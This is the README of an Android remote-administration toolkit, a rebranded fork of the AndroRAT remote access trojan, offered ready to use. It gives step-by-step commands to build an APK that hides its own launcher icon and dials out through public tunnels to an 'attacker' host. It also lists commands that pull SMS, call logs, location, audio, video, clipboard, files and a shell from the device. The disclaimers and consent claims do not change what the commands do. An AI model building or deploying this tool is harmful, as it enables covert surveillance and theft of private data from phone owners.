<div align="center">

<img src="docs/banner.png" width="90%" alt="AndroGuardian banner">

# AndroGuardian

**Remote device administration &amp; security-research toolkit for Android.**

*Your device. Your rules. Full visibility, zero surprises.*

[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![Python 3.6+](https://img.shields.io/badge/python-3.6%2B-blue.svg)](https://www.python.org/)
[![Android 5.0+](https://img.shields.io/badge/android-5.0%2B-brightgreen.svg)](https://developer.android.com)
[![targetSdk 30](https://img.shields.io/badge/targetSdk-30-orange.svg)](SETUP.md)
[![Tests](https://img.shields.io/badge/tests-56%20passing-success.svg)](#-tests--ci)

</div>

> **AndroGuardian** is a client/server remote-administration toolkit for Android
> devices **you own or are explicitly authorized to manage** — lab phones,
> test benches, and device fleets under your care. A Java/Android agent dials
> out to your Python console; you get an interpreter, a live **web dashboard**,
> and a full payload suite — with a hard rule: **no keylogging, no hidden input
> capture, ever.**

> 📘 **New here?** Follow **[SETUP.md](SETUP.md)** — the complete step-by-step
> guide: prerequisites, APK build, local + internet sessions, web console,
> command reference, verification checklist and troubleshooting.

---

## Table of contents

- [🛡 What makes it "Guardian"](#-what-makes-it-guardian)
- [✨ Highlights](#-highlights)
- [⚠ Security notice — read this first](#-security-notice--read-this-first)
- [📱 Android support matrix](#-android-support-matrix)
- [🚀 Quick start](#-quick-start)
- [🌐 Tunnels](#-tunnels)
- [🖥 Web console](#-web-console)
- [🎮 Command reference](#-command-reference)
- [📖 Usage details](#-usage-details)
- [🔒 Scope &amp; safety](#-scope--safety)
- [🧪 Tests &amp; CI](#-tests--ci)
- [🛠 Troubleshooting](#-troubleshooting)
- [🗺 Roadmap](#-roadmap)
- [💜 Credits](#-credits)

---

## 🛡 What makes it "Guardian"

| Principle | In practice |
|---|---|
| **Transparent to the operator** | Every command answers — success *or* a clear error. Nothing silently kills the session; a failing payload replies `Command failed: …` instead of going dark. |
| **Transparent to the platform** | Screen capture is **consent-gated** (the OS dialog is shown, as Android requires). No root tricks, no accessibility-service input capture, no keylogger — by design, permanently. |
| **Honest about limits** | Where Android itself says no (background clipboard, hidden IMEIs, silent screenshots), AndroGuardian says so instead of faking it. |
| **Built for modern devices** | `targetSdkVersion 30` clears the Android 14 install floor and the "older version of Android" warning; explicit `exported` flags, `READ_MEDIA_*`, `POST_NOTIFICATIONS` and a 13-permission first-open grant flow are in place. |

> **Identity note:** the app installs with the on-device label **AndroGuardian**
> (package `com.example.reverseshell2` is unchanged). This repository is the
> maintained, updated fork of [karma9874/AndroRAT](https://github.com/karma9874/AndroRAT)
> — full credit to the original project; clone **this** repo, not the old upstream.

## ✨ Highlights

- **Interactive interpreter + web dashboard** — drive the device from the CLI
  or from a live browser console (terminal feed, command runner, event logs,
  error tracker, media dump gallery) over one shared command bus.
- **Full payload suite** — photos, video, audio, screen capture, SMS (any
  Telephony box), call logs, location, clipboard, shell, files, device intel.
- **Build once, run forever** — with `--publish`, the app re-reads
  `tunnel_config.txt` from this repo on every reconnect; flip the endpoint and
  already-installed APKs migrate in ~15 seconds. No rebuild, no reinstall.
- **Free internet tunnels** — `bore` or `Pinggy` (stock ssh). ngrok is gone.
- **Resilient by construction** — the agent reconnects on its own, error paths
  always answer, and a register-level type checker
  ([`tools/verify_method_types.py`](tools/verify_method_types.py)) validates
  every smali method (195/195 clean) so verifier bugs can't ship.

## ⚠ Security notice — read this first

The command channel is **plaintext and unauthenticated**: SMS, call logs,
location, files, shell traffic and commands are readable and modifiable by
anyone on the network path, and the Python listener accepts **any** client
that connects. There is no TLS and no login. Run it only on networks and
against devices you own and are explicitly authorized to test. A tunnel
(see [Tunnels](#-tunnels)) encrypts nothing end-to-end either — the tunnel
operator can read the traffic. A real fix needs an authenticated, encrypted
transport; that migration is the top roadmap item below.

**Disclaimer:** this software is meant for educational and authorized
administration purposes only. You are responsible for complying with local
law and with the consent of the people who use the devices you manage.

## 📱 Android support matrix

| Android | Status |
|---|---|
| 4.x (API 16–19) | No longer installable — `minSdkVersion` is now 21 |
| 5.0 – 5.1 (API 21–22) | Works as originally designed (install-time permissions) |
| 6.0 – 9.0 (API 23–28) | Works; permission prompts appear at first launch (runtime permissions) |
| 10 – 13 (API 29–33) | Works with OS-level limits (below) |
| 14 – 16+ (API 34+) | `targetSdkVersion 30` clears the Android 14 install floor and the stock "older version of Android" warning; explicit `exported` flags and `READ_MEDIA_*` grants are in place; same OS-level limits |

OS-level limits on modern devices (not fixable in app code):

* **IMEI/MEID** are hidden from non-privileged apps since Android 10 — `getSimDetails` reports `unavailable`.
* **Clipboard**: Android 10+ blocks background clipboard reads entirely, so
  `getClipData` momentarily brings a foreground activity up to read it (a
  brief window flash is the OS rule, not a bug).
* **Screen capture** always shows the system consent prompt (and a capture
  indicator on Android 10+) — silent capture is impossible for third-party
  apps on stock Android.
* **Secret dialer code** `*#*#1337#*#*` (control panel) is blocked for non-system apps on Android 8+.
* **Audio recording** requires Android 8.0+ (API 26) — older devices get a clear message instead.
* **Video recording** needs the "display over other apps" grant on Android 7+ (the 1×1 preview surface).
* **OEM battery managers** (Xiaomi, Huawei, Oppo, ...) may still kill the background service despite the legacy target SDK; boot persistence is unreliable on modern devices.

## 🚀 Quick start

### Prerequisites

* Python **3.6+** (tested on 3.11) — no pip dependencies
* Java **8** for the apktool build path (or Android Studio for building from `Android_Code/`)
* Optional, for internet mode: the [`bore`](https://github.com/ekzhang/bore) binary or any stock `ssh` client (see [Tunnels](#-tunnels))

### Install

```bash
git clone https://github.com/singhbhatiaryan/AndroGuardian-.git
cd AndroGuardian-
```

There is nothing to `pip install` — the server is stdlib-only.

> **Windows/Git Bash note:** if cloning fails with `Filename too long`, run
> `git config --system core.longpaths true` from an administrator Git Bash.

> **Windows note:** the examples below say `python` — that is the command that
> works in PowerShell/cmd. `python3` on Windows is the Microsoft Store stub and
> prints "Python was not found". On some Linux/macOS systems the command is
> `python3` instead.

### First session in three commands

```bash
# 1. build the APK through a public tunnel and start the console (bore)
python androRAT.py --build --tunnel bore --tunnel-port 41235 -o guardian.apk

# 2. install guardian.apk on the device and open it once — accept the prompts
#    (the launcher icon hides itself after the first launch)

# 3. operate from the interpreter or the web console at http://127.0.0.1:8787
```

Same-LAN testing needs no tunnel at all:

```bash
python androRAT.py --build -i 192.168.x.x -p 8000 -o guardian.apk
python androRAT.py --shell -i 0.0.0.0 -p 8000
```

## 🌐 Tunnels

ngrok support has been removed (`--ngrok` prints a migration notice).
The APK connects to a **bare TCP socket**, so a tunnel replacement must hand
out a plain `host:port` endpoint. Two free options qualify:

| Provider | Command | Public endpoint | Setup | Caveats |
|---|---|---|---|---|
| **bore** (default) | `--tunnel bore` | `bore.pub:<port>` | `cargo install bore-cli` or a [release binary](https://github.com/ekzhang/bore/releases) | random port per session — pin it with `--tunnel-port` |
| **Pinggy** | `--tunnel pinggy` | `<random>.a.free.pinggy.online:<port>` | nothing (uses stock `ssh`) | 60-minute cap per tunnel; port changes each restart |

```bash
# bore, with a pinned public port so the APK keeps working across restarts
python androRAT.py --build --tunnel bore --tunnel-port 41235 -o guardian.apk
# Pinggy over ssh (zero install; tunnel dies after 60 min on the free tier)
python androRAT.py --build --tunnel pinggy -o guardian.apk
```

**Build once, run forever:** add `--publish` and the app follows endpoint
changes automatically (it re-reads `tunnel_config.txt` in this repo on every
connect). First run `--build --tunnel ... --publish -o guardian.apk`; later
sessions just run `--shell --tunnel ... --publish` — no rebuild, no reinstall.
See SETUP.md §5.4.

### Why not zrok or Cloudflare free tier?

Both were evaluated; **neither can replace ngrok for a bare-socket TCP client**:

* **zrok** — public shares are HTTP/HTTPS only. Raw TCP (`tcpTunnel`) is a
  *private*-share mode: the dialing side must run `zrok access private`,
  which the APK cannot do ([docs](https://netfoundry.io/docs/zrok/concepts/public-shares/)).
* **Cloudflare** — quick tunnels (TryCloudflare) are HTTP/HTTPS only; raw TCP
  is explicitly unsupported. Named tunnels can carry TCP, but the dialing
  side must run `cloudflared access tcp` and pass a Cloudflare Access login
  ([docs](https://developers.cloudflare.com/cloudflare-one/access-controls/applications/non-http/)).

Both become usable the day the transport moves to HTTPS/WebSocket instead of
raw TCP — which would also fix the plaintext-channel problem above (free TLS
from the tunnel). That migration is the top roadmap item.

### Using it over the internet (mobile data / any WiFi)

The architecture is always: **phone dials OUT → tunnel endpoint → your
machine.** No inbound ports are needed on either side. Build through the
tunnel (`--build --tunnel bore --tunnel-port 41235`), install the APK, and the
device connects from anywhere. With the port pinned, **the same APK keeps
working** after your machine reboots. Pick an unguessable pinned port (e.g.
`41235`, not `8080`), keep the web console on `127.0.0.1` with `--web-token`,
and mind the exposure described in the security notice.

## 🖥 Web console

Every server run also starts a **web console** (default `http://127.0.0.1:8787`)
— a live control & telemetry dashboard for the same session the CLI drives:

* **Overview** — session state, device info, counters with sparklines, one-click command cards
* **Terminal** — the live interpreter feed plus a command bar (CLI and console share one command bus, so either can drive the device)
* **Logs** — every session event with level filters, search, export, clear
* **Errors** — grouped issue tracker: message, count, first/last seen, source
* **Dumps** — gallery of captured images, audio, video and text with previews and downloads

The console binds to `127.0.0.1` by default. If you expose it (e.g. `--web-host 0.0.0.0`),
**always** set `--web-token <secret>` — the token is passed as `?token=<secret>`
or `Authorization: Bearer <secret>`. Live updates use Server-Sent Events; all
log events are also persisted under `logs/session-*.log`.

## 🎮 Command reference

```
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID
    takepic [cameraID]         --> takes a picture from the camera
    screenshot                 --> captures the screen (OS consent prompt on device)
    startVideo [cameraID]      --> starts recording video
    stopVideo                  --> stops recording and returns the video file
    startAudio                 --> starts recording audio
    stopAudio                  --> stops recording and returns the audio file
    getSMS [box]               --> returns SMS of any provider box in a file
                                   (inbox, sent, draft, outbox, failed, queued, ...)
    getCallLogs                --> returns call logs in a file
    shell                      --> interactive sh shell on the device
    vibrate [n]                --> vibrates the device n times
    getLocation                --> returns the current location
    getIP                      --> returns the device IP
    getSimDetails              --> returns SIM details (IMEI hidden on Android 10+)
    getClipData                --> returns clipboard text (foreground grab on 10+)
    getMACAddress              --> returns the device MAC address
    clear                      --> clears the screen
    exit                       --> closes the session (the device reconnects on its own)
```

Inside the sh shell:

```
    get [full_file_path]        --> downloads a file (up to 16 MB)
    put [filename]              --> uploads a file to the device (/sdcard/temp/)
```

Dumps land in `Dumps/` (audio as `.m4a`, video as `.mp4`, pictures as `.jpg`,
screenshots as `.png`). Every command answers even on failure — a broken
payload returns a clear error line (`Command failed: …`, `No call logs found
on the device`, …) instead of silence.

> **Screenshot note:** screen capture uses Android's MediaProjection API,
> which **always shows a system consent dialog on the device** (and a capture
> indicator on Android 10+). Silent screen capture is not possible for
> third-party apps on stock Android — if the prompt is declined, the command
> returns an empty result and the console logs the failure. On a hidden-icon
> install under Android 10+, grant the overlay once so the consent screen can
> appear: `adb shell appops set com.example.reverseshell2 SYSTEM_ALERT_WINDOW allow`.

### Interpreter in action

* Generating the APK
<p align="center">
  <img src="Screenshots/6.JPG" width="800"/>
</p>

* Interpreter commands
<p align="center">
  <img src="Screenshots/1.JPG" width="800"/>
</p>

## 📖 Usage details

### Available modes

* `--build` — build the Android APK
* `--shell` — interactive interpreter for connected devices
* `--tunnel [bore|pinggy]` — expose the listener over a free public TCP tunnel
* `--tunnel-port` — pin the public tunnel port (bore only)

### `build` mode

```
Usage:
  python androRAT.py --build --tunnel [bore|pinggy] [flags]
  Flags:
    -p, --port              LOCAL port to forward (optional, default 8000)
    -o, --output            Name for the apk file (optional, default "karma.apk")
    --tunnel-port           Pin the PUBLIC tunnel port (bore only)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

```
Usage:
  python androRAT.py --build [flags]
  Flags:
    -i, --ip                Attacker IP or hostname (required)
    -p, --port              Attacker port number (required, 1-65535)
    -o, --output            Name for the apk file (optional)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

The apktool path builds from `Compiled_apk/` — a legacy decompiled-APK smali
snapshot kept in manual sync with the fixed sources in `Android_Code/`. You
can also build from source: import [Android_Code](Android_Code) into Android
Studio, set the endpoint in
[config.java](Android_Code/app/src/main/java/com/example/reverseshell2/config.java),
and use *Build → Generate Signed APK(s)*.

> **How the apktool build configures the APK:** `build()` patches the IP,
> port and icon flag into `Compiled_apk/.../config.smali` from the same
> validated CLI values (port range and host format are checked first), runs
> apktool + signer with argument lists (never through a shell), and then
> **restores the original smali file** — the tracked tree no longer gets
> dirty and a smali layout change can no longer silently corrupt the config
> (the patch validates its own result and aborts otherwise).

> **Protocol note:** the Java sources in `Android_Code/` speak the framed
> protocol v2 (length-prefixed frames, no in-band sentinels, synchronized
> writers). The Python server auto-detects and also accepts the old
> sentinel protocol used by the prebuilt smali snapshot in `Compiled_apk/`.

### `shell` mode

```
Usage:
  python androRAT.py --shell [flags]
  Flags:
    -i, --ip                Listener IP address (0.0.0.0 to accept from anywhere)
    -p, --port              Listener port number
    --web-port              Web console port (default 8787; 0 disables)
    --web-host              Web console bind address (default 127.0.0.1)
    --web-token             Require this token for the web console
```

After starting `shell` mode you get the interpreter when a device connects.
When a session closes the listener keeps running — the device reconnects on
its own.

### Examples

```bash
# public tunnel build (also starts the listener + web console)
python androRAT.py --build --tunnel bore -o guardian.apk

# same-LAN build with your own IP
python androRAT.py --build -i 192.168.x.x -p 8000 -o guardian.apk

# interpreter only
python androRAT.py --shell -i 0.0.0.0 -p 8000
```

## 🔒 Scope &amp; safety

AndroGuardian draws hard lines, and they are part of the product:

* **No keylogger. No accessibility-based input or text capture. No hidden
  credential harvesting.** These are the core of stalkerware and are refused
  permanently — not "planned", *refused*.
* **Screen capture is consent-gated** by the OS. We do not work around it.
* **Authorized devices only** — your lab phones, your fleet, devices whose
  owners know and consent to management. Undisclosed surveillance of other
  people is out of scope and illegal in most jurisdictions.
* **The channel is plaintext** — treat the tunnel endpoint like an open port
  (see the security notice above).

## 🧪 Tests &amp; CI

* `python -m pytest tests/` — **56 tests**: protocol session layer (framing,
  split/merged messages, disconnects), web console, logger, smali config
  patcher, input validation, file-transfer parsing, and a **device simulator**
  that drives the real session loop against a scripted fake device speaking
  the agent's exact wire format.
* `python tools/verify_method_types.py <file.smali>` — register-type checker
  for smali methods (the exact bug class ART punishes with `VerifyError`).
  Current status: **195/195 methods clean**.
* `python tools/verify_smali_structure.py <file.smali | dir>` — structural
  checker for the other `VerifyError` class: crossing try regions (dex
  requires nested/disjoint), `move-exception` outside handler entries, and
  fall-through into handlers. Full tree: **2,490 files / 20,163 methods clean**.
* GitHub Actions runs the Python tests and builds the Android app
  (`./gradlew assembleDebug testDebugUnitTest` from `Android_Code/`) on every
  push, and uploads the debug APK as a workflow artifact.

### Bundled build binaries

The apktool build uses two prebuilt jars in `Jar_utils/`. Pinned checksums:

```
bdeb66211d1dc1c71f138003ce35f6d0cd19af6f8de7ffbdd5b118d02d825a52  Jar_utils/apktool.jar
47ae984df200afbae292d6f950e517afb445d3c902a1edc7717a82c513c5e772  Jar_utils/sign.jar
```

Generated build output (`Compiled_apk/build/`, `Android_Code/app/release/`,
`*.apk`, `*.aab`) is not tracked in git.

## 🛠 Troubleshooting

* **"bore not found on PATH"** — install it (`cargo install bore-cli`) or use `--tunnel pinggy` (stock ssh).
* **Device won't connect** — check the endpoint printed at build time; a
  random tunnel port changes on restart (pin with `--tunnel-port`, or rebuild).
* **Commands return "Command failed: …"** — that is the safety net telling you
  exactly what the payload hit (a missing permission, an OEM quirk). Grant the
  permission in system settings and retry.
* **Permission dialog never appears / features return "unavailable"** — grant
  the permissions manually in system settings (the first-open flow requests
  13 of them); Android 10+ hides IMEI and background clipboard from every app.
* **Screenshot says "Unable to capture"** — the consent prompt was declined or
  couldn't be shown; on hidden installs grant the overlay once
  (`adb shell appops set com.example.reverseshell2 SYSTEM_ALERT_WINDOW allow`).
* **Video fails on Android 7+** — grant "display over other apps" to the app.
* **Java not installed or found** — the apktool path needs Java 8 on PATH.
* **Build corrupts config / fails at patching** — the patcher validates the
  smali layout and refuses to guess; rebuild `Compiled_apk` from source if the
  snapshot diverged.

## 🗺 Roadmap

* ~~Ngrok support~~ → replaced with bore/pinggy tunnels
* ~~Remote endpoint config (`--publish`)~~ → shipped
* ~~Screenshot command~~ → shipped (MediaProjection, consent-gated)
* ~~Modern manifest / targetSdk round~~ → shipped (30, above the warning floor,
  below the background-service cliff)
* Move the transport to HTTPS/WebSocket (enables zrok/Cloudflare free tiers and encrypts the channel)
* Authenticated sessions (pre-shared key handshake)
* Raise targetSdk towards 33+ (needs a foreground-service start-path rework)
* Regenerate the `Compiled_apk` smali snapshot from the fixed sources
* Multi-client support

## 💜 Credits

Built on [karma9874/AndroRAT](https://github.com/karma9874/AndroRAT) —
deep thanks to the original author and community.

[![rayep](https://avatars.githubusercontent.com/u/40718616?v=4&s=60)](https://github.com/rayep)

## License

AndroGuardian is licensed under the MIT license — see [LICENSE](LICENSE) for details.
